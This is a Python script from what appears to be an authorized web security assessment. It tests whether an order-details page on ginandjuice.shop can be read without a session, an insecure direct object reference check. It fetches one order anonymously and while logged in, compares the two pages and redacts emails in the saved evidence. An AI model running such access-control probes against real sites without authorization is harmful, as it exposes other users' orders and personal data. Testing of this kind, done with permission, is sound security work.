"""IDOR step (2): read an order with no session at all.

Step (1) cannot produce a new order — the account answers "Unable to process
transaction because user is flagged for deletion". The account does own older
orders, though, and one of them is the id that already answered 200 to a
cookieless request during round 9. Reading it now, from a fresh opener with no
cookie jar, is the same question the approved step (2) asks: does the endpoint
authorize by session, or does the id alone suffice?

Both views are fetched so the report can show they are the same record: one
with the authenticated session, one with nothing. Any email in the body is
redacted in the printed evidence.
"""
from __future__ import annotations

import difflib
import http.cookiejar
import json
import re
import urllib.error
import urllib.request
from pathlib import Path

OUT = Path("labs/real-world/gj-r15")
BASE = "https://ginandjuice.shop"
ORDER_ID = "0254809"
UA = "Udjat/1.2 (authorized verifier; one anonymous GET of an owned order)"
EMAIL_RX = re.compile(r"[\w.+-]+@[\w-]+\.[\w.-]+")


def fetch(op, url):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    with op.open(req, timeout=25) as resp:
        return resp.status, resp.read().decode("utf-8", "replace")


def text_of(html):
    return " ".join(re.sub(r"<[^>]+>", " ", html).split())


def redact(s):
    return EMAIL_RX.sub("<redacted-email>", s)


anon = urllib.request.build_opener()          # no cookie processor at all
jar = http.cookiejar.LWPCookieJar(str(OUT / "idor-session.jar"))
jar.load(ignore_discard=True, ignore_expires=True)
authed = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

url = f"{BASE}/order/details?orderId={ORDER_ID}"
anon_status, anon_html = fetch(anon, url)
auth_status, auth_html = fetch(authed, url)

print(f"anonymous -> {anon_status} ({len(anon_html)} bytes)")
print(f"logged in -> {auth_status} ({len(auth_html)} bytes)")
(OUT / "step2b-anonymous.html").write_text(anon_html, encoding="utf-8")
(OUT / "step2b-authenticated.html").write_text(auth_html, encoding="utf-8")

anon_text, auth_text = text_of(anon_html), text_of(auth_html)
print("\n-- anonymous body text --")
print(redact(anon_text)[:900])

signals = {
    "order_number_present": ORDER_ID in anon_html,
    "contains_product": "Sloe Gin Timer Kit" in anon_html,
    "contains_total": bool(re.search(r"\$\s?\d", anon_html)),
    "login_form": bool(re.search(r"action=[\"']?/login", anon_html, re.I)),
    "email_redacted": redact(anon_text) != anon_text,
    "bodies_identical": anon_html == auth_html,
    "similarity": round(difflib.SequenceMatcher(
        None, anon_text, auth_text).ratio(), 3),
}
for k, v in signals.items():
    print(f"  {k}: {v}")

(OUT / "step2b-idor.json").write_text(json.dumps({
    "order_id": ORDER_ID,
    "anonymous_status": anon_status, "anonymous_len": len(anon_html),
    "authenticated_status": auth_status, "authenticated_len": len(auth_html),
    "signals": signals,
    "anonymous_text_redacted": redact(anon_text)[:1500],
}, indent=2, ensure_ascii=False), encoding="utf-8")
